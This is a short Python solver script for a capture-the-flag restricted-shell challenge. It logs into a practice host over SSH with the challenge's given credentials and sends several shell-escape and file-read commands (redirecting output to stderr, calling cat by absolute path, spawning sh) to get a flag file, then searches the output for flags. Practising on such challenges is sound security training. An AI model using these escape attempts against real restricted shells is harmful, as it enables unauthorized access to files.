#!/usr/bin/env python3
import re
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10218
USER = "level1"
PASSWORD = "level1"


def read_some(chan, timeout=0.8):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(4096).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def send(chan, line, delay=0.8):
    chan.send(line + "\n")
    return read_some(chan, delay)


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=160, height=50)
    transcript = [read_some(chan, 1.5)]

    attempts = [
        "cat flag.txt >&2",
        "/bin/cat /home/level1/flag.txt >&2",
        "sh",
        "cat /home/level1/flag.txt >&2",
        "exit",
    ]
    for line in attempts:
        out = send(chan, line, 1.0)
        transcript.append(f"\n$ {line}\n{out}")

    chan.close()
    client.close()
    text = "".join(transcript)
    sys.stdout.write(text)
    flags = sorted(set(re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+", text)))
    if flags:
        print("\nFOUND_FLAGS=" + ",".join(flags))
        return 0
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
